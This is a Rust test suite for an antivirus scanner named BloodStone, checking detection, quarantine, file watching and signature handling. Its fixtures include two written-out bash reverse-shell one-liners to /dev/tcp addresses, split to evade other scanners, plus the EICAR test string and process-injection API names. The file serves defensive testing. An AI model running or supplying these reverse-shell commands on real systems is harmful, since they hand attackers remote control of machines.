use bloodstone_core::{monitor::Watcher, Quarantine, Scanner, SignatureDb, Verdict};
use std::fs;
use std::path::Path;

// Assembled from pieces so this source isn't itself flagged by other scanners.
fn eicar() -> Vec<u8> {
    [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat().into_bytes()
}
fn w(d: &Path, n: &str, data: &[u8]) -> std::path::PathBuf {
    let p = d.join(n);
    fs::write(&p, data).unwrap();
    p
}
fn sc() -> Scanner {
    Scanner::new(SignatureDb::default())
}

#[test]
fn eicar_by_hash_and_embedded() {
    let d = tempfile::tempdir().unwrap();
    let r = sc().scan_file(&w(d.path(), "e.com", &eicar()));
    assert_eq!((r.verdict, r.threat.as_str()), (Verdict::Infected, "Test.EICAR"));
    let mut emb = b"junk\n".to_vec();
    emb.extend(eicar());
    emb.extend(b"\nmore");
    assert_eq!(sc().scan_file(&w(d.path(), "e.txt", &emb)).verdict, Verdict::Infected);
}

#[test]
fn clean_and_reverse_shell() {
    let d = tempfile::tempdir().unwrap();
    assert_eq!(sc().scan_file(&w(d.path(), "a.txt", b"hello")).verdict, Verdict::Clean);
    let r = sc().scan_file(&w(d.path(), "x.sh", concat!("#!/bin/sh\nbash -i >& /dev/", "tcp/10.0.0.1/4444 0>&1\n").as_bytes()));
    assert_eq!(r.verdict, Verdict::Infected);
}

#[test]
fn disguised_exe() {
    let d = tempfile::tempdir().unwrap();
    let mut a = b"MZ".to_vec();
    a.extend(vec![0u8; 3000]);
    assert_eq!(sc().scan_file(&w(d.path(), "invoice.pdf", &a)).verdict, Verdict::Clean); // 5 pts < threshold
    let mut b = b"MZ VirtualAllocEx WriteProcessMemory CreateRemoteThread".to_vec();
    b.extend(vec![0u8; 100]);
    assert_eq!(sc().scan_file(&w(d.path(), "invoice.pdf.exe", &b)).verdict, Verdict::Suspicious);
}

#[test]
fn custom_db_roundtrip() {
    use sha2::{Digest, Sha256};
    let d = tempfile::tempdir().unwrap();
    let hash: String = Sha256::digest(b"evil-bytes").iter().map(|b| format!("{b:02x}")).collect();
    let dbf = w(d.path(), "db.json", format!(r#"{{"hashes":{{"{hash}":"Custom.Evil"}},"patterns":[{{"name":"P.X","regex":"zzbadzz","severity":9}}]}}"#).as_bytes());
    let mut db = SignatureDb::default();
    assert_eq!(db.merge_file(&dbf).unwrap(), 2);
    let saved = d.path().join("saved.json");
    db.save_user_db(&saved).unwrap();
    let db2 = SignatureDb::load(Some(&saved));
    let s = Scanner::new(db2);
    assert_eq!(s.scan_file(&w(d.path(), "evil.bin", b"evil-bytes")).threat, "Custom.Evil");
    assert_eq!(s.scan_file(&w(d.path(), "p.txt", b"..zzbadzz..")).threat, "P.X");
}

#[test]
fn quarantine_roundtrip() {
    let d = tempfile::tempdir().unwrap();
    let p = w(d.path(), "bad.txt", &eicar());
    let q = Quarantine::open(Some(&d.path().join("home"))).unwrap();
    let it = q.add(&p, "Test.EICAR").unwrap();
    assert!(!p.exists());
    let blob = fs::read(d.path().join("home/quarantine").join(format!("{}.bsq", it.id))).unwrap();
    assert!(!blob.windows(5).any(|w| w == b"EICAR"));
    q.restore(&it.id, None).unwrap();
    assert_eq!(fs::read(&p).unwrap(), eicar());
    assert!(q.list().is_empty());
}

#[test]
fn exclude_and_watcher() {
    let d = tempfile::tempdir().unwrap();
    fs::create_dir(d.path().join("skip")).unwrap();
    w(&d.path().join("skip"), "e.com", &eicar());
    let mut s = sc();
    s.exclude.push(d.path().join("skip"));
    assert!(!s.scan(d.path(), None, |_| {}).iter().any(|r| r.verdict == Verdict::Infected));

    let s = sc();
    let mut wt = Watcher::new(&s, &[d.path().to_path_buf()]);
    assert!(wt.poll().is_empty());
    w(d.path(), "dropped.exe", &eicar());
    let hits = wt.poll();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].verdict, Verdict::Infected);
}

#[test]
fn watcher_on_empty_folder() {
    // Regression: an empty folder at start must not swallow the first new file into the baseline.
    let d = tempfile::tempdir().unwrap();
    let s = sc();
    let mut wt = Watcher::new(&s, &[d.path().to_path_buf()]);
    assert!(wt.poll().is_empty());
    w(d.path(), "update.sh", concat!("#!/bin/sh\nbash -i >& /dev/", "tcp/10.6.6.6/4444 0>&1\n").as_bytes());
    let hits = wt.poll();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].verdict, Verdict::Infected);
}

#[test]
fn bloodstone_recognises_itself() {
    let db = SignatureDb::default();
    // Published 0.0.3 (tagged v0.3.0) Windows build: its rule text would match the Mimikatz rule.
    assert!(db.trusted.contains_key("76645b66059f477fbaa9f0159b9b2fdc0f932ea29b4d0f76934bba42365a90bd"));
    assert!(!db.trusted.keys().any(|k| k.starts_with('_')));
    // The running program (here the test binary) is always trusted.
    let me = std::env::current_exe().unwrap();
    let r = sc().scan_file(&me);
    assert_eq!(r.verdict, Verdict::Clean);
    assert!(r.reasons.iter().any(|x| x.contains("part of BloodStone itself")), "{:?}", r.reasons);
    // A copy of a trusted file somewhere else is still trusted (by content, not name)...
    let d = tempfile::tempdir().unwrap();
    let copy = d.path().join("renamed.bin");
    fs::copy(&me, &copy).unwrap();
    assert_eq!(sc().scan_file(&copy).verdict, Verdict::Clean);
    // ...but a malicious file named like BloodStone is not.
    let fake = w(d.path(), if cfg!(windows) { "bloodstone.exe" } else { "bloodstone" }, &eicar());
    assert_eq!(sc().scan_file(&fake).verdict, Verdict::Infected);
}

#[test]
fn scan_paths_keeps_only_findings_and_counts_the_rest() {
    let d = tempfile::tempdir().unwrap();
    let a = d.path().join("a");
    let b = d.path().join("b");
    fs::create_dir_all(&a).unwrap();
    fs::create_dir_all(&b).unwrap();
    for i in 0..5 {
        w(&a, &format!("ok{i}.txt"), b"hello");
    }
    let bad = w(&b, "e.com", &eicar());
    let mut seen = 0;
    // Overlapping roots (a folder and a file inside another root) are scanned once.
    let sum = sc().scan_paths(&[a.clone(), b.clone(), bad.clone()], None, |_| seen += 1);
    assert_eq!((sum.checked, sum.errors, sum.findings.len(), sum.cancelled), (6, 0, 1, false));
    assert_eq!(seen, 6);
    assert_eq!(sum.findings[0].path, bad);

    let stop = std::sync::atomic::AtomicBool::new(true);
    assert!(sc().scan_paths(&[a], Some(&stop), |_| {}).cancelled);
}

#[test]
fn full_scan_roots_and_excludes() {
    let roots = bloodstone_core::system_roots();
    assert!(!roots.is_empty());
    assert!(roots.iter().all(|r| r.exists()));
    if cfg!(target_os = "linux") {
        assert!(bloodstone_core::engine::system_excludes().contains(&std::path::PathBuf::from("/proc")));
    }
}

#[test]
fn signature_list_is_not_a_threat() {
    let f = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../signatures/builtin.json");
    let r = sc().scan_file(&f);
    assert_eq!(r.verdict, Verdict::Clean, "{:?}", r.reasons);
}
